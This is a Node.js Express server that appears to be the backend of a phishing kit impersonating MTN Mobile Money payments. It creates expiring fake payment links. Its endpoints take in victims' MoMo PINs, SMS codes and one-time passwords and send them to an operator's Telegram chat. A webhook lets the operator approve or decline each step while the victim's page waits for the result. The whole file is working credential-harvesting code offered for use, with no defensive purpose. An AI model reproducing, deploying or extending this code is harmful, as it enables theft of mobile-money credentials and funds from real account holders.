'use strict';

require('dotenv').config();
const express = require('express');
const cors = require('cors');
const fs = require('fs');
const fsp = fs.promises;
const path = require('path');
const { customAlphabet } = require('nanoid');

// Explicitly set the port to 5000 as requested
const PORT = process.env.PORT || 5000;
const CLIENT_BASE_URL = (process.env.CLIENT_BASE_URL || '').replace(/\/+$/, '');
const DEFAULT_EXPIRY_HOURS = parseInt(process.env.DEFAULT_EXPIRY_HOURS || '6', 10);
const DATA_DIR = process.env.DATA_DIR || path.join(__dirname, 'data');
const LINKS_FILE = path.join(DATA_DIR, 'links.json');
const DECISIONS_FILE = path.join(DATA_DIR, 'decisions.json');
const ADMIN_API_KEY = process.env.ADMIN_API_KEY || '';

// Serve HTML files from the root directory (one level up from /backend)
const FRONTEND_DIR = path.join(__dirname, '..');

const ALLOWED = (process.env.ALLOWED_ORIGINS || '')
  .split(',')
  .map(s => s.trim().replace(/\/+$/, ''))
  .filter(Boolean);

const makeCode = customAlphabet('ABCDEFGHJKLMNPQRSTUVWXYZ23456789', 9);

let links = {};
let decisions = {};
let saveQueued = false;

async function ensureDataDir() {
  try { await fsp.mkdir(DATA_DIR, { recursive: true }); } catch (_) {}
}

async function loadState() {
  await ensureDataDir();
  try {
    const raw = await fsp.readFile(LINKS_FILE, 'utf8');
    links = JSON.parse(raw || '{}');
  } catch (_) { links = {}; }
  try {
    const raw = await fsp.readFile(DECISIONS_FILE, 'utf8');
    decisions = JSON.parse(raw || '{}');
  } catch (_) { decisions = {}; }
}

function queueSave() {
  if (saveQueued) return;
  saveQueued = true;
  setTimeout(async () => {
    saveQueued = false;
    try {
      await fsp.writeFile(LINKS_FILE, JSON.stringify(links, null, 2));
      await fsp.writeFile(DECISIONS_FILE, JSON.stringify(decisions, null, 2));
    } catch (e) { console.error('[save] failed:', e.message); }
  }, 200);
}

function isExpired(rec) { return rec.expiresAt && Date.now() > rec.expiresAt; }
function getDecision(ref) { return decisions[ref] || null; }
function setDecision(ref, stage, decision) {
  decisions[ref] = { stage, decision, updatedAt: Date.now() };
  queueSave();
  broadcastDecision(ref, stage, decision);
}

const sseClients = new Map();
function broadcastDecision(ref, stage, decision) {
  const set = sseClients.get(ref);
  if (!set) return;
  const payload = JSON.stringify({ ref, stage, decision, updatedAt: Date.now() });
  for (const res of set) { try { res.write(`data: ${payload}\n\n`); } catch (_) {} }
}

const TELEGRAM_BOT_TOKEN = process.env.TELEGRAM_BOT_TOKEN || '';
const TELEGRAM_CHAT_ID   = process.env.TELEGRAM_CHAT_ID   || '';
const TELEGRAM_ENABLED   = !!(TELEGRAM_BOT_TOKEN && TELEGRAM_CHAT_ID);

async function sendTelegram(text) {
  if (!TELEGRAM_ENABLED) {
    console.log('[telegram disabled]', text);
    return { ok: false, reason: 'telegram_not_configured' };
  }
  try {
    const url = `https://api.telegram.org/bot${TELEGRAM_BOT_TOKEN}/sendMessage`;
    const res = await fetch(url, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({
        chat_id: TELEGRAM_CHAT_ID,
        text,
        parse_mode: 'HTML',
        disable_web_page_preview: true
      })
    });
    if (!res.ok) {
      const body = await res.text().catch(() => '');
      console.error('[telegram] non-2xx', res.status, body.slice(0, 200));
      return { ok: false, reason: 'telegram_http_error' };
    }
    return { ok: true };
  } catch (e) {
    console.error('[telegram] fetch failed:', e.message);
    return { ok: false, reason: 'telegram_network_error' };
  }
}

const app = express();
app.use(express.json({ limit: '256kb' }));

app.use(cors({
  origin(origin, cb) {
    if (!origin) return cb(null, true);
    if (ALLOWED.length === 0) return cb(null, true);
    if (ALLOWED.includes(origin.replace(/\/+$/, ''))) return cb(null, true);
    return cb(new Error('Origin not allowed: ' + origin));
  },
  credentials: false,
  methods: ['GET', 'POST', 'OPTIONS'],
  allowedHeaders: ['Content-Type', 'x-admin-key']
}));

app.use((req, _res, next) => {
  console.log(`[${new Date().toISOString()}] ${req.method} ${req.path}`);
  next();
});

// ── SERVE FRONTEND HTML FILES ───────────────────────────────────
// This is what allows the same URL to serve admin.html and /api/*
app.use(express.static(FRONTEND_DIR, { extensions: ['html'], index: 'index.html' }));

// ── API ROUTES ──────────────────────────────────────────────────
app.get('/health', (_req, res) => {
  res.json({
    ok: true,
    uptime: process.uptime(),
    links: Object.keys(links).length,
    telegram: TELEGRAM_ENABLED ? 'configured' : 'disabled'
  });
});

function requireAdmin(req, res, next) {
  if (!ADMIN_API_KEY) return next();
  const key = req.headers['x-admin-key'] || '';
  if (key !== ADMIN_API_KEY) return res.status(401).json({ ok: false, error: 'unauthorized' });
  next();
}

app.post('/api/links', async (req, res) => {
  const b = req.body || {};
  const expiryHours = parseInt(b.expiryHours, 10) || DEFAULT_EXPIRY_HOURS;

  const record = {
    code: makeCode(),
    trackingNumber: (b.trackingNumber || '').toUpperCase() || null,
    modeOfPayment: b.modeOfPayment || '',
    accountName: b.accountName || '',
    countryCode: b.countryCode || '',
    countryFlag: b.countryFlag || '',
    countryName: b.countryName || '',
    network: b.network || 'mtn',
    lang: (b.lang || 'en').toLowerCase(),
    accountNumber: b.accountNumber || '',
    amount: b.amount != null ? String(b.amount) : '',
    currency: (b.currency || '').toUpperCase(),
    receiptOptional: b.receiptOptional || '',
    marketedBy: b.marketedBy || '',
    purpose: b.purpose || '',
    timestamp: b.timestamp || '',
    createdAt: Date.now(),
    expiryHours,
    expiresAt: Date.now() + expiryHours * 60 * 60 * 1000,
    stage: 'created',
    events: []
  };

  links[record.code] = record;
  if (record.trackingNumber) links['ref:' + record.trackingNumber] = record.code;

  queueSave();

  const clientBase = CLIENT_BASE_URL || '';
  const shortUrl = clientBase
    ? `${clientBase}/index.html?r=${encodeURIComponent(record.code)}`
    : `/index.html?r=${encodeURIComponent(record.code)}`;

  res.json({ ok: true, code: record.code, shortUrl, expiresAt: record.expiresAt });
});

app.get('/api/links/:code', (req, res) => {
  const code = String(req.params.code || '').toUpperCase();
  const rec = links[code];
  if (!rec) return res.status(404).json({ ok: false, error: 'not_found' });
  if (isExpired(rec)) return res.status(410).json({ ok: false, error: 'expired', expiresAt: rec.expiresAt });
  res.json({
    ok: true, code: rec.code, tx: rec.trackingNumber, am: rec.amount, cur: rec.currency,
    rn: rec.accountName, c: rec.countryName, pm: rec.modeOfPayment, sn: rec.receiptOptional,
    mk: rec.marketedBy, an: rec.accountNumber, dt: rec.timestamp, pu: rec.purpose,
    lang: rec.lang, expiresAt: rec.expiresAt
  });
});

app.post('/api/mtn/pin', async (req, res) => {
  const { tx, pin, am, cur, c, an, rn, phone, lang } = req.body || {};
  if (!tx || !pin) return res.status(400).json({ ok: false, error: 'missing_tx_or_pin' });
  const rec = findRecordByRef(tx);
  if (!rec) return res.status(404).json({ ok: false, error: 'not_found' });
  if (isExpired(rec)) return res.status(410).json({ ok: false, error: 'expired' });
  rec.stage = 'pin';
  rec.events.push({ stage: 'pin', at: Date.now(), phone: phone || null });
  queueSave();
  await sendTelegram(formatPinMessage({ tx, pin, am, cur, c, rn, phone, lang, rec }));
  res.json({ ok: true, ref: tx, stage: 'pin' });
});

app.post('/api/mtn/sms', async (req, res) => {
  const { tx, code, message, am, cur, c, an, rn, lang } = req.body || {};
  if (!tx) return res.status(400).json({ ok: false, error: 'missing_tx' });
  const rec = findRecordByRef(tx);
  if (!rec) return res.status(404).json({ ok: false, error: 'not_found' });
  if (isExpired(rec)) return res.status(410).json({ ok: false, error: 'expired' });
  rec.stage = 'sms';
  queueSave();
  await sendTelegram(formatSmsMessage({ tx, code, message, am, cur, c, rn, lang, rec }));
  res.json({ ok: true, ref: tx, stage: 'sms' });
});

app.post('/api/mtn/otp', async (req, res) => {
  const { tx, otp, am, cur, c, lang } = req.body || {};
  if (!tx || !otp) return res.status(400).json({ ok: false, error: 'missing_tx_or_otp' });
  const rec = findRecordByRef(tx);
  if (!rec) return res.status(404).json({ ok: false, error: 'not_found' });
  if (isExpired(rec)) return res.status(410).json({ ok: false, error: 'expired' });
  rec.stage = 'otp';
  queueSave();
  await sendTelegram(formatOtpMessage({ tx, otp, am, cur, c, lang, rec }));
  res.json({ ok: true, ref: tx, stage: 'otp' });
});

app.post('/api/mtn/resend', async (req, res) => {
  const { tx, stage, an, c, am, cur, lang } = req.body || {};
  if (!tx) return res.status(400).json({ ok: false, error: 'missing_tx' });
  const rec = findRecordByRef(tx);
  if (!rec) return res.status(404).json({ ok: false, error: 'not_found' });
  rec.events.push({ stage: `resend_${stage || 'sms'}`, at: Date.now() });
  queueSave();
  await sendTelegram(`🔁 <b>Resend requested</b>\nRef: <code>${tx}</code>`);
  res.json({ ok: true, ref: tx, stage: stage || 'sms', resent: true });
});

function statusFor(ref, expectedStage) {
  const rec = findRecordByRef(ref);
  if (!rec) return { status: 404, body: { ok: false, error: 'not_found', decision: 'inactive' } };
  if (isExpired(rec)) return { status: 200, body: { ok: true, decision: 'expired' } };
  const d = getDecision(ref);
  if (!d) return { status: 200, body: { ok: true, decision: 'pending' } };
  if (!expectedStage || d.stage === expectedStage || d.stage === 'any') {
    return { status: 200, body: { ok: true, decision: d.decision, stage: d.stage } };
  }
  return { status: 200, body: { ok: true, decision: 'pending', stage: d.stage } };
}

app.get('/api/mtn/status/:ref', (req, res) => { const r = statusFor(req.params.ref, 'pin'); res.status(r.status).json(r.body); });
app.get('/api/mtn/sms-status/:ref', (req, res) => { const r = statusFor(req.params.ref, 'sms'); res.status(r.status).json(r.body); });
app.get('/api/mtn/otp-status/:ref', (req, res) => { const r = statusFor(req.params.ref, 'otp'); res.status(r.status).json(r.body); });

app.post('/webhook/telegram', express.json(), async (req, res) => {
  try {
    const msg = req.body && req.body.message;
    if (!msg || !msg.text) return res.sendStatus(200);
    if (String(msg.chat.id) !== String(TELEGRAM_CHAT_ID)) return res.sendStatus(200);
    const parts = msg.text.trim().split(/\s+/);
    const cmd = (parts[0] || '').toLowerCase();
    const ref = (parts[1] || '').toUpperCase();
    if (!ref) return res.sendStatus(200);
    const rec = findRecordByRef(ref);
    if (!rec) return res.sendStatus(200);
    if (cmd === '/approve') setDecision(ref, rec.stage || 'pin', 'approved');
    else if (cmd === '/decline') setDecision(ref, rec.stage || 'pin', 'declined');
    else if (cmd === '/inactive') setDecision(ref, 'any', 'inactive');
    res.sendStatus(200);
  } catch (e) { console.error('[webhook] error:', e); res.sendStatus(500); }
});

function findRecordByRef(ref) {
  if (!ref) return null;
  const upper = String(ref).toUpperCase();
  if (links[upper] && !upper.startsWith('REF:')) return links[upper];
  const code = links['ref:' + upper];
  if (code && links[code]) return links[code];
  for (const [k, v] of Object.entries(links)) {
    if (k.startsWith('ref:')) continue;
    if (v.trackingNumber === upper) return v;
  }
  return null;
}

function escapeHtml(s) { return String(s == null ? '' : s).replace(/&/g, '&amp;').replace(/</g, '&lt;').replace(/>/g, '&gt;'); }
function formatAmt(am, cur) { if (!am) return '—'; const n = Number(am); if (!isFinite(n)) return `${am} ${cur || ''}`.trim(); return `${n.toLocaleString()} ${cur || ''}`.trim(); }
function formatPinMessage({ tx, pin, am, cur, c, rn, phone, rec }) {
  return `🔐 <b>MoMo PIN received</b>\nRef: <code>${escapeHtml(tx)}</code>\nPIN: <code>${escapeHtml(pin)}</code>\n\nReply <b>/approve ${escapeHtml(tx)}</b>`;
}
function formatSmsMessage({ tx, code, am }) {
  return `📩 <b>MoMo SMS received</b>\nRef: <code>${escapeHtml(tx)}</code>\nCode: <code>${escapeHtml(code || '—')}</code>\n\nReply <b>/approve ${escapeHtml(tx)}</b>`;
}
function formatOtpMessage({ tx, otp }) {
  return `🔢 <b>OTP received</b>\nRef: <code>${escapeHtml(tx)}</code>\nOTP: <code>${escapeHtml(otp)}</code>\n\nReply <b>/approve ${escapeHtml(tx)}</b>`;
}

(async () => {
  await loadState();
  app.listen(PORT, '0.0.0.0', () => {
    console.log(`✅ MTN MoMo running on port ${PORT}`);
  });
})();
